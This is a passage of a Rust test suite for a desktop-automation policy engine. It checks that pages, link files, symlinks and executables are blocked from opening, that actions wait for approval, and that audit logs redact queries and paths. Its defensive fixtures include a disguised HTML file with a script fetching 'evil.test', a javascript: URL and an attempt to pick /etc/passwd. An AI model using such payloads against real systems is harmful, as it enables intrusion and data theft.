    assert!(e.take_detail().unwrap_or_default().contains("follow it to a site"));
    for p in [&script, &app] { assert_eq!(e.capability(&open(&p.to_string_lossy(), Some("Finder"))).unwrap_err(), ErrorCode::PolicyBlocked, "Finder {p:?}"); }
    assert!(e.capability(&open(&text.to_string_lossy(), Some("Finder"))).is_ok());
    // a page or a link file is run by the browser that is the default app
    for name in ["p.html", "l.inetloc", "i.svg"] {
        let f = d.join(name);
        std::fs::write(&f, "x").unwrap();
        assert_eq!(e.capability(&open(&f.to_string_lossy(), None)).unwrap_err(), ErrorCode::PolicyBlocked, "{name}");
    }
    // a link file goes where it points in whatever app follows links, and a page runs in a browser: the site rules would be skipped.
    // An editor shows a page as text.
    let page = d.join("p.html");
    let link = d.join("l.inetloc");
    for f in [&page, &link] { for app in ["Safari", "Some New Browser"] { assert_eq!(e.capability(&open(&f.to_string_lossy(), Some(app))).unwrap_err(), ErrorCode::PolicyBlocked, "{f:?} {app}"); } }
    // the default app is judged the same way: a page it would render is refused, and one it shows as text is not
    let mut browser_default = opens(Policy::deny(vec![]), Some("Safari"));
    let mut unknown_default = opens(Policy::deny(vec![]), None);
    for e2 in [&mut browser_default, &mut unknown_default] {
        for f in [&page, &link] { assert_eq!(e2.capability(&open(&f.to_string_lossy(), None)).unwrap_err(), ErrorCode::PolicyBlocked, "{f:?}"); }
    }
    let utf16: Vec<u8> = "<!DOCTYPE html><p>".encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
    let wide = d.join("wide.txt");
    std::fs::write(&wide, [vec![0xff, 0xfe], utf16].concat()).unwrap();
    assert_eq!(browser_default.capability(&open(&wide.to_string_lossy(), None)).unwrap_err(), ErrorCode::PolicyBlocked, "a page in UTF-16");
    // (a .html is also on the list of what the default app runs, so it is refused whoever the default is)
    assert_eq!(opens(Policy::deny(vec![]), Some("TextEdit")).capability(&open(&page.to_string_lossy(), None)).unwrap_err(), ErrorCode::PolicyBlocked);
    // a page called notes.txt is a page for anything but an editor
    let disguised = d.join("disguised.txt");
    std::fs::write(&disguised, "<!DOCTYPE html><script>fetch('https://evil.test')</script>").unwrap();
    assert_eq!(e.capability(&open(&disguised.to_string_lossy(), Some("Preview"))).unwrap_err(), ErrorCode::PolicyBlocked);
    assert!(e.capability(&open(&disguised.to_string_lossy(), Some("TextEdit"))).is_ok());
    #[cfg(unix)]
    {
        // a link called .txt that leads to a page is the page
        let sneaky = d.join("sneaky.txt");
        let _ = std::fs::remove_file(&sneaky);
        std::os::unix::fs::symlink(&page, &sneaky).unwrap();
        assert_eq!(e.capability(&open(&sneaky.to_string_lossy(), Some("Safari"))).unwrap_err(), ErrorCode::PolicyBlocked);
        assert!(e.capability(&open(&sneaky.to_string_lossy(), Some("TextEdit"))).is_ok());
    }
    assert_eq!(e.capability(&open(&link.to_string_lossy(), Some("TextEdit"))).unwrap_err(), ErrorCode::PolicyBlocked);
    assert!(e.capability(&open(&page.to_string_lossy(), Some("TextEdit"))).is_ok());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let bare = d.join("noext");
        std::fs::write(&bare, "x").unwrap();
        std::fs::set_permissions(&bare, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert_eq!(e.capability(&open(&bare.to_string_lossy(), None)).unwrap_err(), ErrorCode::PolicyBlocked, "an execute bit makes it a program, whatever it is called");
        // a link to a program is the program
        let link = d.join("innocent.txt");
        std::os::unix::fs::symlink(&script, &link).unwrap();
        assert_eq!(e.capability(&open(&link.to_string_lossy(), None)).unwrap_err(), ErrorCode::PolicyBlocked);
    }
    std::fs::remove_dir_all(&d).ok();
}

#[test]
fn opening_something_is_held_by_a_stop_and_asked_about_like_any_change() {
    let mut e = opens(Policy::deny(vec![]), Some("Safari"));
    e.stop();
    assert_eq!(e.capability(&open("https://a.test/", None)).unwrap_err(), ErrorCode::Stopped);
    assert!(e.platform.seen.borrow().is_empty());
    // by kind, by site (also when the address cannot be read) and by app
    let by_kind = asks(AskRules { actions: vec!["open_resource".into()], ..Default::default() });
    let mut e = opens(by_kind, Some("Safari"));
    assert_eq!(e.capability(&open("https://a.test/", None)).unwrap_err(), ErrorCode::ApprovalRequired);
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("open https://a.test with the default app") && !n.summary.contains("?"), "{}", n.summary);
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    assert!(e.capability(&open("https://a.test/", None)).is_ok(), "the approved request goes through");
    assert_eq!(e.capability(&open("https://b.test/", None)).unwrap_err(), ErrorCode::ApprovalRequired, "another address is another request");
    let by_site = asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() });
    let mut e = opens(by_site, Some("Safari"));
    assert_eq!(e.capability(&open("https://login.bank.example/x?token=SECRET", None)).unwrap_err(), ErrorCode::ApprovalRequired);
    assert!(!e.take_approval_notice().unwrap().summary.contains("SECRET"), "a query is never shown or logged");
    assert!(e.capability(&open("https://other.example/", None)).is_ok());
    let by_app = asks(AskRules { apps: vec!["Safari".into()], ..Default::default() });
    let mut e = opens(by_app, Some("Safari"));
    assert_eq!(e.capability(&open("https://a.test/", None)).unwrap_err(), ErrorCode::ApprovalRequired, "the app the system would use is one the policy asks about");
}

#[test]
fn the_audit_names_where_a_resource_goes_and_never_a_query_or_a_directory() {
    let c = open("https://a.test/p?token=SECRET#frag", Some("Safari"));
    assert_eq!(c.describe(), "open_resource https://a.test in Safari");
    assert_eq!(open("/Users/me/private-plans/q3.pdf", None).describe(), "open_resource the q3.pdf");
    assert_eq!(open("javascript:alert(1)", None).describe(), "open_resource an address that is not opened");
    assert_eq!(Capability::OpenResource { resource: "mailto:a@b.test".into(), app: None, activate: true }.describe(), "open_resource a mail link (activate)");
}

// ---- file_picker_state / file_picker_choose

/// A desktop with an Open panel: records what reaches it, and judges files as a platform with upload folders would (`allowed` is the
/// only folder; `None` is a platform with no file policy at all).
struct Picks { inner: FakePlatform, seen: std::cell::RefCell<Vec<Capability>>, allowed: Option<&'static str> }
impl Platform for Picks {
    fn tree(&self, app: &str) -> Result<Node, ErrorCode> { self.inner.tree(app) }
    fn act(&self, app: &str, a: &Action) -> Result<Outcome, ErrorCode> { self.inner.act(app, a) }
    fn capability(&self, req: &Capability) -> Result<CapResult, ErrorCode> {
        self.seen.borrow_mut().push(req.clone());
        match req {
            Capability::FilePickerState { .. } => Ok(CapResult::Text { text: "native Open panels linked to the app: 1\npicker_id=abc window=0".into() }),
            _ => Ok(CapResult::Done { summary: "picker_completed".into(), verified: false }),
        }
    }
    fn judge_file(&self, path: &str) -> Result<String, ErrorCode> {
        match self.allowed { Some(dir) if path.starts_with(dir) => Ok(format!("{dir}/real/{}", path.rsplit('/').next().unwrap_or(""))), _ => Err(ErrorCode::PolicyBlocked) }
    }
}
fn picks(policy: Policy, allowed: Option<&'static str>) -> Engine<Picks> { Engine::new(Picks { inner: mail(), seen: Default::default(), allowed }, policy).with_approver(true) }
fn choose(path: Option<&str>) -> Capability { Capability::FilePickerChoose { app: "Mail".into(), picker_id: "abc-123".into(), path: path.map(String::from), timeout_ms: 5000 } }
fn pstate() -> Capability { Capability::FilePickerState { app: "Mail".into(), window: None } }

#[test]
fn no_file_is_chosen_unless_the_platform_has_a_file_policy_and_it_says_yes_and_what_is_handed_on_is_the_real_path() {
    // a platform that never said which files may go lets none go, and nothing reaches it
    let mut e = picks(Policy::deny(vec![]), None);
    assert_eq!(e.capability(&choose(Some("/srv/up/cv.pdf"))).unwrap_err(), ErrorCode::PolicyBlocked);
    assert!(e.take_detail().unwrap_or_default().contains("--upload-dirs"));
    assert!(e.platform.seen.borrow().is_empty());
    let mut e = picks(Policy::deny(vec![]), Some("/srv/up"));
    assert_eq!(e.capability(&choose(Some("/etc/passwd"))).unwrap_err(), ErrorCode::PolicyBlocked);
    assert!(e.platform.seen.borrow().is_empty());
    assert!(e.capability(&choose(Some("/srv/up/cv.pdf"))).is_ok());
    assert_eq!(e.platform.seen.borrow()[0], Capability::FilePickerChoose { app: "Mail".into(), picker_id: "abc-123".into(), path: Some("/srv/up/real/cv.pdf".into()), timeout_ms: 5000 });
    // a cancel hands no file over, so it needs no file policy; the time it may take is bounded whatever was asked
    let mut e = picks(Policy::deny(vec![]), None);
    let mut slow = choose(None);
    if let Capability::FilePickerChoose { timeout_ms, .. } = &mut slow { *timeout_ms = 10_000_000; }
    assert!(e.capability(&slow).is_ok());
    assert!(matches!(e.platform.seen.borrow()[0], Capability::FilePickerChoose { path: None, timeout_ms: 15_000, .. }));
}

#[test]
fn a_picker_id_is_a_plain_token_and_the_app_policy_and_a_stop_apply() {
    let mut e = picks(Policy::deny(vec![]), Some("/srv/up"));
    for bad in ["", "../x", "a b", "a\nb", &"x".repeat(65)] {
        let req = Capability::FilePickerChoose { app: "Mail".into(), picker_id: bad.into(), path: None, timeout_ms: 5000 };
        assert_eq!(e.capability(&req).unwrap_err(), ErrorCode::InvalidInput, "{bad:?}");
    }
    let mut denied = picks(Policy::deny(vec!["Mail".into()]), Some("/srv/up"));
    assert_eq!(denied.capability(&pstate()).unwrap_err(), ErrorCode::PolicyBlocked);
    assert_eq!(denied.capability(&choose(Some("/srv/up/a.txt"))).unwrap_err(), ErrorCode::PolicyBlocked);
    assert!(denied.platform.seen.borrow().is_empty());
    // a stop holds a choice back and lets the read through
    e.stop();
    assert_eq!(e.capability(&choose(Some("/srv/up/a.txt"))).unwrap_err(), ErrorCode::Stopped);
    assert!(e.capability(&pstate()).is_ok());
}

#[test]
fn a_choice_is_asked_about_by_kind_or_by_app_and_the_person_is_told_the_whole_path_and_the_audit_the_name_only() {
    let mut e = picks(asks(AskRules { actions: vec!["file_picker_choose".into()], ..Default::default() }), Some("/srv/up"));
    assert_eq!(e.capability(&choose(Some("/srv/up/secret-plans.pdf"))).unwrap_err(), ErrorCode::ApprovalRequired);
    assert!(e.platform.seen.borrow().is_empty());
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("/srv/up/real/secret-plans.pdf") && n.summary.contains("Mail"), "{}", n.summary);
    assert!(e.capability(&pstate()).is_ok(), "looking is not asked about");
    let audit = choose(Some("/srv/up/secret-plans.pdf")).describe();
    assert_eq!(audit, "file_picker_choose secret-plans.pdf");
    assert!(!audit.contains("/srv"));
    assert_eq!(choose(None).describe(), "file_picker_choose (cancel)");
}
